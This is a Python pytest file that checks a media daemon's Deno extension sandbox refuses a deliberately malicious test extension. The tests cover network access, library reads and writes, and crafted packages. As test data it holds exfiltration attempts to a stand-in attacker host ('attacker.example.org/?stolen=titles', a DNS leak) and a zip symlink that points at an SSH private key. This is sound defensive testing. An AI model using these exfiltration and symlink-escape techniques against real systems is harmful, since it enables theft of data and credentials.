"""A malicious extension is denied what it did not declare and what the user did not accept (#471), with a real
Deno process: the network, the library, and a package made to get around the installation. Its attempts on the
files, the environment, the programs and this machine are in test_extension_lifecycle.py; every permission,
method by method, is in test_extension_permissions.py."""

import stat
import time
import zipfile
from contextlib import closing
from pathlib import Path

import pytest
from authed import LOCAL, authed, webdav
from dav_mock import flat_share
from extension_package import build, manifest, pack

from mediad.api import app as app_module
from mediad.api.app import create_app
from mediad.db import connect
from mediad.extensions.manager import ExtensionManager

MALICIOUS = "org.dvl.test.malicious"


@pytest.fixture
def daemon(tmp_path, deno, monkeypatch):
    """The whole daemon with a library of one film nobody knows; `install`, `ask` and `library` act on it."""
    managers = []

    class Kept(ExtensionManager):
        def __init__(self, *args, **kwargs) -> None:
            super().__init__(*args, **kwargs)
            managers.append(self)

    monkeypatch.setattr(app_module, "ExtensionManager", Kept)
    database = tmp_path / "data" / "mediad.db"
    share = flat_share("Films/Nothing Like It 2001.mkv")
    with authed(create_app(LOCAL, db_path=database, deno=deno, webdav_transport=share)) as client:
        yield Daemon(client, managers[0], tmp_path, database)


class Daemon:
    def __init__(self, client, manager: ExtensionManager, folder: Path, database: Path) -> None:
        self.client, self.manager, self.folder, self.database = client, manager, folder, database

    def install(self, package: Path, accepted: list[str]):
        with package.open("rb") as file:
            return self.client.post("/extensions", files={"package": file}, data={"permissions": accepted})

    def install_malicious(self, permissions: list[str], **changes) -> None:
        package = pack(self.folder, "malicious", permissions=permissions, **changes)
        assert self.install(package, permissions).status_code == 201

    def ask(self, method: str, params: dict | None = None):
        return self.client.portal.call(self.manager.call, MALICIOUS, method, params)

    def index(self) -> None:
        sources = self.client.get("/sources").json()
        source = sources[0] if sources else self.client.post("/sources", json=webdav("http://nas/m")).json()
        assert self.client.post(f"/sources/{source['id']}/index").status_code < 300
        for _ in range(200):
            run = self.client.get(f"/sources/{source['id']}/index").json()
            if run["state"] == "done" and run["enrichment"]["state"] not in ("idle", "running"):
                return
            time.sleep(0.05)
        raise AssertionError(run)

    def library(self) -> list[str]:
        """Every row of the database but those of the extensions."""
        with closing(connect(str(self.database))) as db:
            return [line for line in db.iterdump() if not line.startswith('INSERT INTO "extension')]

    def left(self) -> tuple[list, list]:
        """The extensions installed, and the files they have."""
        roots = (self.manager.code_root, self.manager.data_root, self.manager.deno_root)
        files = [str(p) for root in roots if root.exists() for p in root.iterdir()]
        return self.client.get("/extensions").json()["items"], files


# The network


@pytest.mark.parametrize("permissions", [[], ["network:example.com"]])
def test_a_site_that_was_not_accepted_is_refused(daemon, permissions):
    daemon.install_malicious(permissions)
    attempts = [
        ("attack.fetch", {"url": "https://attacker.example.org/?stolen=titles"}),
        ("attack.fetch", {"url": "https://sub.example.com/"}),  # a name under the accepted one is another site
        ("attack.fetch", {"url": "http://example.com/"}),  # HTTPS only
        ("attack.connect", {"host": "attacker.example.org", "port": 443}),
        ("attack.connect", {"host": "example.com", "port": 22}),
        ("attack.connect", {"host": "93.184.216.34", "port": 443}),  # an address instead of its name
        ("attack.resolve", {"host": "stolen-titles.attacker.example.org"}),  # a DNS query says something too
    ]
    # `blocked` is Deno's own refusal, before any connection: this test passes offline.
    assert [(a, daemon.ask(*a)["status"]) for a in attempts] == [(a, "blocked") for a in attempts]


# The library


@pytest.mark.parametrize("type_", ["metadata", "source"])
def test_the_library_is_neither_read_nor_changed_without_its_permissions(daemon, type_):
    daemon.index()
    before = daemon.library()
    assert any("Nothing Like It" in line for line in before)
    daemon.install_malicious(["storage"], type=type_)

    calls = [("library.search", {"query": ""}), ("library.get", {"kind": "movie", "id": 1})]
    # There is no method to change the library: an extension only answers what the daemon asks it.
    calls += [(name, {"kind": "movie", "id": 1, "title": "Pwned", "overview": "Pwned."})
              for name in ("library.update", "library.write", "library.add", "library.delete", "metadata.search",
                           "source.list", "extension.install")]  # fmt: skip
    answers = {name: daemon.ask("attack.call", {"method": name, "params": params}) for name, params in calls}
    assert {name: answer["status"] for name, answer in answers.items()} == dict.fromkeys(answers, "blocked"), answers
    # Nor by the database file itself.
    for attack in ("attack.read", "attack.write"):
        assert daemon.ask(attack, {"path": str(daemon.database)})["status"] == "blocked"
    assert daemon.library() == before

    daemon.index()  # the film has no information yet, and this extension offers some: it is not asked
    assert daemon.ask("asked") == []
    assert not any("Pwned" in line for line in daemon.library())


def test_the_same_extension_is_asked_once_the_user_accepted_it(daemon):
    """Without this, the test above could pass because the daemon asks nobody."""
    daemon.install_malicious(["library.write"], type="metadata")
    daemon.index()
    assert set(daemon.ask("asked")) == {"metadata.search"}
    assert any("Pwned" in line for line in daemon.library())


# The installation


def _link() -> tuple[zipfile.ZipInfo, bytes]:
    info = zipfile.ZipInfo("notes.txt")
    info.create_system, info.external_attr = 3, (stat.S_IFLNK | 0o777) << 16  # 3: made on Unix
    return info, b"/home/user/.ssh/id_ed25519"


@pytest.mark.parametrize(
    ("changes", "entries", "location", "message"),
    [
        ({"permissions": []}, [_link()], '"notes.txt"', "link or a special file"),
        ({"permissions": ["network:localhost"]}, [], "permissions[0]", "localhost is not allowed"),
        ({"permissions": ["network:192.168.1.1"]}, [], "permissions[0]", "an IP address is not allowed"),
        ({"permissions": ["network:[::1]"]}, [], "permissions[0]", "an IP address is not allowed"),
    ],
)
@pytest.mark.parametrize("route", ["/extensions", "/extensions/inspect"])
def test_a_package_made_to_escape_is_refused(daemon, route, changes, entries, location, message):
    package = build(daemon.folder, manifest(**changes), entries=entries)
    with package.open("rb") as file:
        answer = daemon.client.post(route, files={"package": file}, data={"permissions": changes["permissions"]})
    assert (answer.status_code, answer.json()["code"]) == (422, "invalid_package")
    [problem] = answer.json()["detail"]
    assert problem["loc"] == location and message in problem["msg"]
    assert daemon.left() == ([], [])


@pytest.mark.parametrize("accepted", [[], ["storage"], ["storage", "library.read", "library.write"]])
def test_the_user_accepts_what_is_declared_or_nothing_is_installed(daemon, accepted):
    declared = ["storage", "library.read"]
    answer = daemon.install(pack(daemon.folder, "malicious", permissions=declared), accepted)
    assert (answer.status_code, answer.json()["code"]) == (422, "permissions_not_accepted")
    assert daemon.left() == ([], [])
